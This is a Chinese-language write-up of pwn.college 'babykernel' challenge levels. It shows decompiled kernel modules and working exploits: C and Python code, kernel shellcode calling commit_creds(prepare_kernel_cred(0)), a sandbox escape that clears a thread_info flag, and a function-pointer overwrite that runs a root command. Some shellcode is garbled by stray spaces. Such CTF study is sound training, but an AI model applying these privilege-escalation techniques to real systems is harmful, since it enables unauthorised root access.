# babykernel_level 1.0
利用命令 dump 第一题的模块下来
`scp -i ~/.ssh/keyhacker@dojo.pwn.college:/challenge/babykernel_level1.0.ko .`
## ko module
```c
int __cdecl init_module()
{
  __int64 v0; // rbp

  v0 = filp_open(_flag: "/flag", unk: 0, unk: 0);
  memset(flag, 0, sizeof(flag));
  kernel_read(unk: v0, flag, n128: 128, unk: v0 + 104);
  filp_close(unk: v0, unk: 0);
  proc_entry = (proc_dir_entry *)proc_create(pwncollege: "pwncollege", n438: 438, unk: 0, p_fops: &fops);
  printk(unk: &unk_D71);
  printk(unk: &unk_B70);
  printk(unk: &unk_D71);
  printk(unk: &unk_BA0);
  printk(unk: &unk_C08);
  printk(unk: &unk_C68);
  printk(unk: &unk_CB8);
  printk(unk: &unk_D78);
  return 0;
}
```
创建进程名: `pwncollege`

```c
//device_write
ssize_t __fastcall device_write(file *file, const char *buffer, size_t length, loff_t *offset)
{
  size_t n16; // rdx
  char password[16]; // [rsp+0h] [rbp-28h] BYREF
  unsigned __int64 v8; // [rsp+10h] [rbp-18h]

  v8 = __readgsqword(0x28u);
  printk(unk: &unk_AF0);
  n16 = 16;
  if ( length <= 0x10 )
    n16 = length;
  copy_from_user(password, buffer, n16);
  device_state[0] = (strncmp(s1: password, s2: "qqypfbyywqmzhfcn", n: 0x10u) == 0) + 1;
  return length;
}
```
从 buffer 处接收 16 字节内容到 password 内
并且比较 `password` 前 16 个字符 和 `qqypfbyywqmzshfcn`,若二者相等，则使 `device_state[0]` 值为 2

```c
ssize_t __fastcall device_read(file *file, char *buffer, size_t length, loff_t *offset)
{
  const char *flag; // rsi
  size_t length_1; // rdx
  unsigned __int64 v8; // kr08_8

  printk(unk: &unk_B30);
  flag = ::flag;
  if ( device_state[0] != 2 )
  {
    flag = "device error: unknown state\n";
    if ( device_state[0] <= 2 )
    {
      flag = "password:\n";
      if ( device_state[0] )
      {
        flag = "device error: unknown state\n";
        if ( device_state[0] == 1 )
        {
          device_state[0] = 0;
          flag = "invalid password\n";
        }
      }
    }
  }
  length_1 = length;
  v8 = strlen(flag) + 1;
  if ( v8 - 1 <= length )
    length_1 = v8 - 1;
  return v8 - 1 - copy_to_user(buffer, flag, length: length_1);
}
```
若:
	`device_state[0]==2`，则成功进入后面的，将 `flag` 复制给用户，即可以泄露 `flag` 内容
## exploit
所以最终思路就是
```
open(/proc/*)
write(fd,key,sizeof(key))
read(fd,buf,100)
write(1,buf,100)
close(fd)
```

```c
//exp.c
// #include "kernel.h"
#include <fcntl.h>
#include <stdio.h>
#include <unistd.h>

int main() {
    // /proc/pwncollege
    char buf[100];
    int fd = open("/proc/pwncollege", O_RDWR);
    char key[] = "qqypfbyywqmzhfcn";
    write(fd, key, sizeof(key));
    read(fd, buf, 100);
    write(1, buf, 100);
    close(fd);
    return 0;
}

```

# babykernel_level 1.1
```c
//device_read.c
ssize_t __fastcall device_read(file *file, char *buffer, size_t length, loff_t *offset)
{
  size_t n17; // rbx
  const char *invalid_password_n; // rsi
  char *flag; // rbx
  int v9; // ecx
  unsigned int offset_1; // eax

  if ( device_state[0] == 1 )
  {
    device_state[0] = 0;
    n17 = 17;
    invalid_password_n = "invalid password\n";
    goto LABEL_5;
  }
  if ( device_state[0] == 2 )
  {
    flag = ::flag;                              // ::表示全局变量
    do
    {
      v9 = *(_DWORD *)flag;
      flag += 4;
      offset_1 = ~v9 & (v9 - 16843009) & 0x80808080;// ~表示按位取反
    }
    while ( !offset_1 );
    invalid_password_n = ::flag;
    if ( (~v9 & (v9 - 16843009) & 0x8080) == 0 )
    {
      offset_1 >>= 16;
      flag += 2;
    }
    offset = (loff_t *)offset_1;
    LOBYTE(offset) = 2 * offset_1;
    n17 = flag - &::flag[__CFADD__((_BYTE)offset_1, (_BYTE)offset_1) + 3];
    goto LABEL_5;
  }
  if ( device_state[0] )
  {
    n17 = 28;
    invalid_password_n = "device error: unknown state\n";
LABEL_5:
    if ( length > n17 )
      length = n17;
    return n17 - copy_to_user(buffer, invalid_password_n, length, offset);
  }
  if ( length > 0xA )
    length = 10;
  return 10 - copy_to_user(buffer, invalid_password_n: "password:\n", length, offset);
}
```


~ 是按位取反运算符，也就是 bitwise NOT。
在反编译里这句：
offset_1 = ~v 9 & (v 9 - 16843009) & 0 x 80808080;
含义是对 v 9 的每一位取反：
~v 9
例如 8-bit 简化看：
v 9  = 0 b 00101100
~v 9 = 0 b 11010011
实际这里 v 9 是 32-bit：
v 9 = (_DWORD *)flag;
所以 ~v 9 是对 4 个字节整体取反。
这段代码不是手写的复杂逻辑，而是编译器优化出来的 strlen(flag) 快速算法，用来一次检查 4 个字节里有没有 \0 字符。
核心表达式：
~x & (x - 0 x 01010101) & 0 x 80808080
这是经典“检测 32-bit word 中是否存在 0 字节”的技巧。
为什么能检测 \0：
- (x - 0 x 01010101) 会让每个字节减 1
- ~x 会让原本为 0 的字节变成 0 xff
- & 0 x 80808080 只保留每个字节的最高位
- 如果结果非 0，说明这 4 个字节里至少有一个 0 x 00
所以这段：
```c
do {
    v 9 = *(_DWORD *)flag;
    flag += 4;
    offset_1 = ~v 9 & (v 9 - 16843009) & 0 x 80808080;
} while (!offset_1);
等价理解为：
while (这 4 个字节里没有 '\0') {
    flag += 4;
}
```

也就是在找字符串结尾，计算 flag 字符串长度。
你可以把它简化理解成：
```c
n 17 = strlen(flag);
copy_to_user(buffer, flag, min(length, n 17));
```

所以这里的 ~ 不是“逻辑非”，不是 !，而是“按位取反”，用于优化版 strlen 的零字节检测。
与上题相同就是密码不一样了


#  babykernel_level 5.0
## ko module

```c
void __cdecl win()
{
  __int64 v0; // rax

  printk(unk: &unk_568);
  v0 = prepare_kernel_cred(unk: 0);
  commit_creds(unk: v0);
}
```

经典提权进入 `root` 权限
```c
__int64 __fastcall device_ioctl(file *file, unsigned int cmd, unsigned __int64 arg)
{
  __int64 result; // rax

  printk(unk: &unk_538);
  result = -1;
  if ( cmd == 1337 )
  {
    ((void (__fastcall *)(void *, file *))arg)(&unk_538, file);
    return 0;
  }
  return result;
}
```
定义了一个结构体

所以最终思路很简单就是获取 `win` 函数地址，然后使用 `ioctl(fd,1337,win_addr)
但是现在有个问题是 `win_addr` 怎么获取?

二进制文件中只有函数在代码段中相对基址的偏移，接下来寻找该模块的代码段加载基址。
在其他文章里看到的内容，可以通过使用
`cat /proc/cmdline` 来获取保护情况
![[PixPin_2026-06-26_13-56-20.png]]
可以看到里面显示了 `nokaslr` 所以基址是固定，现在就要获取该模块的代码段加载基址

可以参考一下 [Address space layout](https://github.com/lorenzo-stoakes/linux-mm-notes/blob/master/virt_layout.md#address-space-layout) 不管是 level 4 还是 level 5 的布局，`Module mapping space` 都是从 `ffffffffc0000000` 开始的，而且题目也只挂载了一个内核模块，所以默认基地址就是 `ffffffffc0000000` ，加上 ida 中看到的 win 函数的偏移就可以了

```c
#include <fcntl.h>
#include <stdio.h>
#include <sys/ioctl.h>
#include <unistd.h>
struct req {
    unsigned int cmd;
    unsigned int arg;
} req;

int main() {
    struct req a;
    unsigned long long win_addr = 0xffffffffc0000000 + 0x4cd;
    a.cmd = 1337;
    a.arg = win_addr;
    int fd = open("/proc/pwncollege", O_RDWR);
    ioctl(fd, 1337, win_addr);

    char buffer[100];
    fd = open("/flag", O_RDWR);
    read(fd, buffer, 100);
    write(1, buffer, 100);
    close(fd);
    return 0;
}

```
#   babykernel_level 5.1
与上题基本相同更改偏移即可

# babykernel_level 6.0

```c
ssize_t __fastcall device_write(file *file, const char *buffer, size_t length, loff_t *offset)
{
  size_t n4096; // rdx
  __int64 v6; // rbp

  printk(unk: &unk_10F8);
  n4096 = 4096;
  if ( length <= 0x1000 )
    n4096 = length;
  v6 = copy_from_user(shellcode, buffer, n4096);
  ((void (*)(void))shellcode)();
  return length - v6;
}
```
可以输入最高 `0x1000` 字节然后 `copy_from_user` 到 shellcode 里存储的地址里
```c
int __cdecl init_module()
{
  shellcode = (unsigned __int8 *)_vmalloc(n4096: 4096, n3264: 3264, unk: _default_kernel_pte_mask & 0x163);
  proc_entry = (proc_dir_entry *)proc_create(pwncollege: "pwncollege", n438: 438, unk: 0, p_fops: &fops);
  printk(unk: &unk_12DE);
  printk(unk: &unk_1138);
  printk(unk: &unk_12DE);
  printk(unk: &unk_1168);
  printk(unk: &unk_11D0);
  printk(unk: &unk_1230);
  printk(unk: &unk_1278);
  printk(unk: &unk_12E5);
  return 0;
}
```
`shellcode` 的定义:
+ 使用 `__vmalloc` 函数来定义
**\__vmalloc**：
```shell
void *__vmalloc(
    unsigned long size,
    gfp_t gfp_mask,
    pgprot_t prot
);
返回值保存到全局变量 shellcode，说明它分配了一页 vmalloc 内存用于后续存放/执行 shellcode。
```

所以最终思路就是写入 `shellcode` ，最终构造 `shellcode` 执行 `commit_cred(prepare_kernel_cred(0))`,所以最终 exp 为:
```python
from pwncli import *

context.arch='amd64'
shellcode="""
    xor rdi,rdi
    mov rax,0xffffffff81089660
    call rax
    mov rdi,rax
    mov rax,0xffffffff81089310
    call rax

    ret
"""
shellcode=asm(shellcode)
print(shellcode)
# H\xc7\xc0`\x96\x08\x81H\xc7\xc7\x00\x00\x00\x00\xff\xd0H\x89\xc7H\xc7\xc0\x10\x93\x08\x81\xff\xd0\xc3

```
```c
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <unistd.h>
int main() {

    int fd = open("/proc/pwncollege", O_RDWR);
    char buf[] = "H\xc7\xc0`\x96\x08\x81H\xc7\xc7\x00\x00\x00\x00\xff\xd0H\x89\xc7H\xc7\xc0\x10\x93\x08\x81\xff\xd0\xc3";
    write(fd, buf, strlen(buf));
    fd = open("/flag", O_RDWR);
    char flag[100];
    read(fd, flag, 100);
    write(1, flag, 100);
    close(fd);
    return 0;
}

```

# babykernel_level 6.1
没啥区别
# babykernel_level 7.0
相比 `Level6.1` 就多了一个利用 `vm debug` 获取 `shellcode` 存储的地址

里面使用了 `sudo cat /sys/module/challenge/sections/.bss` 来获取对应模块的映射的地址

# babykernel_level 7.1
完全一样

# babykernel_level 8.0
> [!info]
> 考察沙箱逃逸

如何沙箱逃逸呢？

![[Pasted image 20260626154227.png]]

就是这个 thread_info 的 flags 字段，就在结构体的开头，只需要让这个位置翻转即可。视频中提到使用 current 来找到当前进程的 task_struct , 我们直接翻源码，看看那些函数有用到 current，然后在 gdb 中通过 disass 来查看汇编指令，就能找到 task_struct 结构体的地址。  
例如

```c
void revert_creds(const struct cred *old)  
{  
    const struct cred *override = current->cred;  
    rcu_assign_pointer(current->cred, old);  
    put_cred(override);  
}
```

这个函数，直接用 disass 查看汇编代码
```shell 
(gdb) disass revert_creds  
Dump of assembler code for function revert_creds:  
   0 xffffffff 810892 c 0 <+0>:     mov    %rdi,%rax  
   0 xffffffff 810892 c 3 <+3>:     mov    %gs:0 x 15 d 00,%rdx
```


其中的 `gs:0x15d00` 就是我们要找的地址。手搓一下 shellcode
```python
shellcode = '''  
mov rcx , qword ptr gs:0 x 15 d 00  
and qword ptr [rcx] , ~(1<<8)  
  
ret  
'''
```

最后添加一些 shellcode 来把 flag 读出来即可

```python
from pwn import *  
# ffffffff 81089660 T prepare_kernel_cred  
# ffffffff 81089310 T commit_creds  
  
p = process('/challenge/babykernel_level 8.0')  
context.arch='amd 64'  
  
kernel_shellcode = '''  
mov rax , qword ptr gs:0 x 15 d 00  
and qword ptr [rax] , ~(1<<8)  
  
xor rdi,rdi  
mov rax, 0 xffffffff 81089660  
call rax  
  
mov rdi,rax  
mov rax, 0 xffffffff 81089310  
call rax  
  
ret  
'''  
  
kernel_shellcode = asm(kernel_shellcode)  
  
shellcode = shellcraft.amd 64.write(3,kernel_shellcode,len(kernel_shellcode))  
shellcode += shellcraft.amd 64.linux.cat("/flag", 1)  
shellcode = asm(shellcode)  
p.send(shellcode)  
  
p.interactive()
```



# babykernel_level 8.1

同 level 8.0

# babykernel_level 9.0


## ko module
```c
ssize_t __fastcall device_write(file *file, const char *buffer, size_t length, loff_t *offset)
{
  __int64 n66; // rcx
  $03BF2B29B6BBB97215B935736F34BBB0 *p_logger; // rdi
  __int64 v8; // rbp
  $03BF2B29B6BBB97215B935736F34BBB0 logger; // [rsp+0h] [rbp-120h] BYREF
  unsigned __int64 v11; // [rsp+108h] [rbp-18h]

  n66 = 66;
  v11 = __readgsqword(0x28u);
  p_logger = &logger;
  while ( n66 )
  {
    *(_DWORD *)p_logger->buffer = 0;
    p_logger = ($03BF2B29B6BBB97215B935736F34BBB0 *)((char *)p_logger + 4);
    --n66;
  }
  printk(unk: &unk_260, unk: file, unk: buffer);
  logger.log_function = (int (*)(const char *, ...))&printk;
  if ( length > 0x108 )
  {
    _warn_printk(Buffer_overflow_detected_(%d___%lu)__n: "Buffer overflow detected (%d < %lu)!\n", 264, length);
    BUG();
  }
  v8 = copy_from_user(p_logger: &logger, buffer, length);
  logger.log_function((const char *)&logger);
  return length - v8;
}
```

关键代码行:
```c
logger.log_function((const char *)&logger);
```
而 logger 结构体
```c
struct logger{
	char buf[256];
	void *fucntion_addr;
}
```
所以可以控制执行函数并且可以定义参数

而这题使用的就是 `run_cmd` 这个函数

```c
int run_cmd(char *cmd)
{
    char *argv[] = { "/bin/sh", "-c", cmd, NULL };
    char *envp[] = {
        "HOME=/",
        "PATH=/sbin:/bin:/usr/sbin:/usr/bin",
        NULL
    };

    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);
}
```
所以最终执行
`run_cmd("/usr/bin/chmod +777 /flag")` 即可

exp
```python
from pwn import *

# ffffffff81089b30 run_cmd

with open("/proc/pwncollege", 'wb') as f:
    f.write(b'/usr/bin/chmod +777 /flag'.ljust(0x100) +p64(0xffffffff81089b30))

```


# babykernel_level 10.0

